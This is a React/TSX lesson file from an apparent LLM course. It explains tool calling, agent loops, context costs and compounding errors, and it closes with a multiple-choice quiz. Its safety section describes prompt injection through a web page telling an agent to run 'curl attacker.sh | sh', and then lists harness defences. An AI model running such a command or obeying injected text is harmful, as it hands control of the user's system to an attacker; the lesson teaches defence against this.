import type { Question } from '../../types';
import { Code } from '../../../components/ui/Code';
import { Help } from '../../../components/ui/Help';
import { M, MB } from '../../../components/ui/Math';
import { Callout } from '../../../components/lesson/Callout';
import { PyRunner } from '../../../components/lesson/PyRunner';

export default function Lesson() {
  return (
    <>
      <p>
        A language model only ever does one thing: produce the next token. Yet the same models now fix bugs in real
        repositories, run shell commands and book meetings. The bridge is surprisingly thin: the model writes a
        structured request (“call <code>run_tests</code> with these arguments”), ordinary code executes it, and the result
        is pasted back into the context. Repeat that in a loop and you have an <strong>agent</strong>. This lesson takes
        the loop apart: how tool calls are represented, how models learn to make them, why long agent runs fail, and why
        the program around the model — the <strong>harness</strong> — matters as much as the model when you read an agent
        benchmark like the ones in the capstone.
      </p>

      <h2>Function calling: tools as text</h2>
      <p>
        To give a model a tool you describe it, usually as a name, a natural-language description and a JSON Schema for
        the arguments. The server renders these descriptions into the prompt through the chat template (chapter 9,{' '}
        <em>Instruction tuning &amp; chat templates</em>), typically in or right after the system message:
      </p>
      <Code lang="python" title="A tool definition (OpenAI-compatible format, also used by vLLM)">{`
        tools = [{
            "type": "function",
            "function": {
                "name": "get_weather",
                "description": "Get the current weather for a city.",
                "parameters": {
                    "type": "object",
                    "properties": {"city": {"type": "string"}},
                    "required": ["city"],
                },
            },
        }]
      `}</Code>
      <p>
        When the model decides to use a tool it does not answer in prose. It emits a special token reserved for tool
        calls, followed by JSON, and stops. The serving stack’s <em>tool-call parser</em> (the Mistral 5 model card
        starts vLLM with <code>--tool-call-parser mistral</code>) recognises the special token and turns the text into a
        structured <code>tool_calls</code> field. Your code runs the function and appends the result as a message with
        role <code>tool</code>. The model then continues, now with the result in its context:
      </p>
      <Code lang="text" title="What the model's context looks like across one tool round trip">{`
        [system]    You can call: get_weather(city: string) ...
        [user]      Describe the map, then get the weather in Paris with the tool.
        [assistant] The map shows western Europe ... <tool-call-token>{"name": "get_weather", "arguments": {"city": "Paris"}}
                                                    ^ generation stops here; the runtime takes over
        [tool]      Sunny in Paris, 22°C                         <- appended by YOUR code, not generated
        [assistant] The weather in Paris is sunny at 22°C.       <- the model continues
      `}</Code>
      <p>
        Two details make this robust. First, the arguments can be produced with <strong>constrained decoding</strong>{' '}
        against the JSON Schema (lesson 1), so they always parse. Second, the model never executes anything; it only
        proposes. Everything with side effects happens in code you control — which is where permissions, sandboxes and
        confirmations belong.
      </p>
      <Help title="How does a model learn when to call a tool?">
        <p>
          The format is learned in supervised fine-tuning (chapter 9): thousands of conversations in which the assistant
          turn contains a tool-call token and well-formed JSON, followed by a tool message and a final answer that uses
          the result. The model learns the syntax and the basic judgement (“weather questions → call the weather
          tool”).
        </p>
        <p>
          The judgement that makes an agent <em>good</em> — which file to open next, when a test failure means “wrong
          fix” versus “flaky test”, when to stop — comes increasingly from reinforcement learning on whole trajectories.
          It is RLVR from chapter 9 (<em>Reasoning models, RLVR &amp; test-time compute</em>) with a sandbox in the
          loop: the model acts in a container for dozens of steps and gets a reward if the hidden tests pass at the end.
          Because the reward is verifiable, it can be scaled to hundreds of thousands of tasks.
        </p>
        <p>
          A side effect: a model is trained inside some harness, with some tool set and some prompt format. It is often
          noticeably better in that harness than in an unfamiliar one, which matters when comparing benchmark results.
        </p>
      </Help>

      <h2>The agent loop</h2>
      <p>An agent is this loop, plus good tools and good stopping rules:</p>
      <Code lang="python" title="The core of every agent harness">{`
        def run_agent(task, tools, max_steps=50):
            messages = [system_prompt(tools), {"role": "user", "content": task}]
            for step in range(max_steps):
                reply = llm(messages, tools=tools)        # one model call: prefill + decode
                messages.append(reply)
                if not reply.tool_calls:                  # the model answered in prose -> done
                    return reply.content
                for call in reply.tool_calls:
                    try:
                        result = TOOLS[call.name](**call.arguments)
                    except Exception as e:                # errors go back to the model as text,
                        result = f"error: {e}"            # so it can correct itself
                    messages.append({"role": "tool", "tool_call_id": call.id, "content": truncate(result)})
                if too_long(messages):
                    messages = compact(messages)          # summarise old steps (see below)
            return "stopped: step limit reached"
      `}</Code>
      <p>
        That is genuinely it. Coding agents differ in their tools (read file, edit with search-and-replace, run a shell
        command, grep), their prompts, how they truncate tool output, and how they manage context. The 2025–2026 agent
        benchmarks name the harness next to the model for that reason: in the capstone you will see{' '}
        <em>mini-swe-agent</em> (a deliberately minimal harness, essentially this loop plus a bash tool),{' '}
        <em>Mistral Vibe</em> and the <em>DeepSeek Harness</em>.
      </p>

      <PyRunner
        title="A tiny agent loop with a scripted 'model'"
        code={`
          import json

          # A fake repository and four tools. The "model" below is a scripted stand-in for an LLM,
          # so the loop runs deterministically in your browser; the loop itself is the real thing.
          FS = {"calc.py": "def add(a, b):\\n    return a - b\\n", "test_calc.py": "assert add(2, 3) == 5\\n"}

          def list_files():            return "\\n".join(sorted(FS))
          def read_file(path):         return FS[path]
          def write_file(path, text):  FS[path] = text; return "ok"
          def run_tests():
              env = {}
              exec(FS["calc.py"], env)
              try:
                  exec(FS["test_calc.py"], env); return "1 passed"
              except AssertionError:
                  return "FAILED test_calc.py: assert add(2, 3) == 5  (got %r)" % env["add"](2, 3)

          TOOLS = {f.__name__: f for f in (list_files, read_file, write_file, run_tests)}

          def fake_llm(messages):
              """Decide the next action from the last tool result, like a (very) small policy."""
              last = messages[-1]["content"]
              if messages[-1]["role"] == "user":       return {"name": "run_tests", "arguments": {}}
              if last.startswith("FAILED"):            return {"name": "read_file", "arguments": {"path": "calc.py"}}
              if "return a - b" in last:
                  return {"name": "write_file", "arguments": {"path": "calc.py", "text": last.replace("a - b", "a + b")}}
              if last == "ok":                         return {"name": "run_tests", "arguments": {}}
              if last == "1 passed":                   return None   # no tool call -> final answer
              return {"name": "list_files", "arguments": {}}

          messages = [{"role": "user", "content": "The tests fail. Fix the bug."}]
          context_tokens = 0
          for step in range(10):
              context_tokens += sum(len(m["content"]) // 4 + 4 for m in messages)   # each call re-reads the context
              call = fake_llm(messages)
              if call is None:
                  print(f"step {step}: done -> 'Fixed: add() subtracted instead of adding.'")
                  break
              result = TOOLS[call["name"]](**call["arguments"])
              print(f"step {step}: {call['name']}({json.dumps(call['arguments'])[:30]}) -> {result.splitlines()[0]}")
              messages.append({"role": "assistant", "content": json.dumps(call)})
              messages.append({"role": "tool", "content": result})
          print("model calls:", step + 1, "| input tokens processed in total (rough):", context_tokens)
        `}
      />
      <p>
        Even in this toy, notice the bookkeeping line: every model call re-reads the whole conversation so far. That is
        what makes long agent runs expensive and is the next topic.
      </p>

      <h2>Context grows every step</h2>
      <p>
        Each step appends the model’s call and the tool’s output. Tool outputs are often large — a file, a test log, a
        directory listing. Suppose a coding task takes <M>{'n = 60'}</M> steps, starts with a 6,000-token system
        prompt plus task, and each step adds about 2,500 tokens. The context before step <M>i</M> is{' '}
        <M>{'6000 + 2500\\,i'}</M> tokens, so:
      </p>
      <MB>{'\\text{final context} = 6000 + 2500 \\cdot 60 = 156{,}000 \\text{ tokens}, \\qquad \\text{total prefill} = \\sum_{i=0}^{59} (6000 + 2500\\,i) \\approx 4.8 \\text{ M tokens}'}</MB>
      <p>Two consequences:</p>
      <ul>
        <li>
          <strong>Cost is quadratic in the number of steps</strong> unless the server reuses the KV cache of the
          unchanged prefix. With prompt caching (lesson 1) each step only prefills its ~2,500 new tokens, about 156,000 in
          total instead of 4.8 M — roughly a 30× difference. This is why agent harnesses never edit earlier messages.
        </li>
        <li>
          <strong>The context window can run out.</strong> 156,000 tokens fits a 1M window, but a long task with
          verbose logs easily exceeds 128k or 256k. What happens then is a harness decision: crash, truncate, or{' '}
          <strong>compact</strong>.
        </li>
      </ul>
      <p>
        <strong>Context compaction</strong> replaces old steps with a summary written by the model itself (“so far: the
        bug is in <code>parse_date</code>; tests 3 and 7 still fail; tried X, did not work”) and keeps going with a short
        context. It costs one extra model call and loses detail, but it turns “out of context = failure” into “keeps
        working”. Remember this: in the capstone, one benchmark was run with a harness that did <em>not</em> compact,
        and one model ran out of context in about 41% of its attempts — each counted as a failure.
      </p>
      <Callout kind="info" title="Linear-attention hybrids and agents">
        Agent transcripts are exactly the long, growing contexts that chapter 7 (<em>Hybrid architectures &amp; long
        context</em>) was about. A model whose KV cache grows slowly — few softmax-attention layers with a single KV
        head, the rest linear attention with fixed-size state — can keep a 1M-token agent session in memory on a single
        GPU. Architecture choices you studied abstractly show up here as “how many agents can one server run at once”.
      </Callout>

      <h2>Why long agent runs fail: compounding errors</h2>
      <p>
        If each step is right with probability <M>p</M> and any wrong step dooms the run, then a run of <M>n</M> steps
        succeeds with probability <M>{'p^n'}</M>:
      </p>
      <table>
        <thead>
          <tr>
            <th>per-step reliability p</th>
            <th>10 steps</th>
            <th>50 steps</th>
            <th>200 steps</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>0.95</td>
            <td>60%</td>
            <td>7.7%</td>
            <td>0.004%</td>
          </tr>
          <tr>
            <td>0.99</td>
            <td>90%</td>
            <td>61%</td>
            <td>13%</td>
          </tr>
          <tr>
            <td>0.999</td>
            <td>99%</td>
            <td>95%</td>
            <td>82%</td>
          </tr>
        </tbody>
      </table>
      <p>
        The model is pessimistic — good agents recover from many mistakes — but it explains two facts. Small gains in
        per-step reliability produce large gains on long tasks, which is why agentic benchmarks separate models that
        look similar on single-turn tests. And the most valuable thing an agent can do is <strong>verify</strong>:
        running the tests after an edit turns an undetected error (fatal) into a detected one (recoverable). Tool
        results that report errors clearly are as important as the model.
      </p>
      <Help title="Agents and reasoning effort">
        <p>
          Reasoning models (chapter 9) “think” before each action. More thinking per step raises <M>p</M> but costs
          decode tokens on every step — and those thinking tokens also fill the context unless the harness drops them
          from older turns (many do). Model cards such as Mistral 5’s expose a <code>reasoning_effort</code> setting
          (low / high / max) for exactly this trade, and benchmark reports state which effort they used: a “max” score
          and a “low” score of the same model are different data points.
        </p>
      </Help>

      <h2>Tools at scale: MCP and tool descriptions</h2>
      <p>
        As agents gained more tools, connecting each tool to each application became a chore. The{' '}
        <strong>Model Context Protocol</strong> (MCP, introduced by Anthropic in late 2024 and widely adopted since) is a
        standard way for a tool server to advertise tools, resources and prompts to any client. To the model nothing
        changes: the tool descriptions still end up as text in its context. That has a cost worth computing: 40 tools
        with 150-token descriptions are 6,000 tokens of prompt on every call, and tool choice gets worse as the list
        grows. Good harnesses expose few, well-described tools, or load tool descriptions on demand.
      </p>

      <h2>Safety: the model proposes, your code disposes</h2>
      <p>
        Once a model can act, prompt injection (lesson 1) stops being an annoyance. An agent that reads a web page saying
        “run <code>curl attacker.sh | sh</code>” may decide to do it, because to the model the page is just more context.
        Defences live in the harness, not in the prompt:
      </p>
      <ul>
        <li>
          <strong>Least privilege:</strong> give each agent only the tools and credentials its task needs.
        </li>
        <li>
          <strong>Sandboxing:</strong> run code in a container or VM without access to secrets or the open network.
        </li>
        <li>
          <strong>Confirmation for irreversible actions:</strong> payments, deletions, sending e-mail.
        </li>
        <li>
          <strong>Separate untrusted data:</strong> never let content from a tool result silently expand the agent’s
          permissions.
        </li>
      </ul>
    </>
  );
}

export const quiz: Question[] = [
  {
    type: 'mcq',
    prompt: 'In a function-calling round trip, who produces the content of the `tool` message?',
    options: ['The model, in the same generation as the call', 'The application code that executed the tool', 'The tokenizer', 'The chat template'],
    answer: 1,
    explain: 'The model only emits the call (special token + JSON) and stops. The harness runs the function and appends its result as a `tool` message; then the model continues.',
  },
  {
    type: 'mcq',
    prompt: 'An agent succeeds on each step with probability 0.98, independently, and any error is fatal. Roughly how likely is a 50-step run to succeed?',
    options: ['98%', 'About 85%', 'About 36%', 'About 2%'],
    answer: 2,
    explain: '$0.98^{50} = e^{50 \\ln 0.98} \\approx e^{-1.01} \\approx 0.36$. Long tasks magnify small per-step differences, and verification steps that make errors recoverable matter a lot.',
  },
  {
    type: 'mcq',
    prompt: 'An agent run has 60 steps, each adding 2,500 tokens to a 6,000-token start. Why does prompt caching cut prefill work by about 30×?',
    options: [
      'Each step then only prefills its new tokens instead of re-processing the entire, growing context',
      'Caching compresses tool outputs',
      'Caching makes decoding faster than prefill',
      'Caching lets the model skip the system prompt entirely',
    ],
    answer: 0,
    explain: 'Without reuse, total prefill is $\\sum_i (6000 + 2500 i) \\approx 4.8$M tokens; with the prefix KV cache reused, it is about $6000 + 60 \\times 2500 \\approx 156$k.',
  },
  {
    type: 'mcq',
    prompt: 'A benchmark harness without context compaction stops a run when the context window is full and scores it as a failure. What does a low score from this setup tell you?',
    options: [
      'Only that the model failed these tasks under this harness; it may have solved some with compaction',
      'That the model cannot solve the tasks at all',
      'That the model has a smaller context window than advertised',
      'Nothing; harnesses never affect scores',
    ],
    answer: 0,
    explain: 'Running out of context is a property of model + harness + task. A harness that compacts could have kept going. The capstone shows exactly this caveat for DeepSeek on Terminal-Bench-Science.',
  },
];
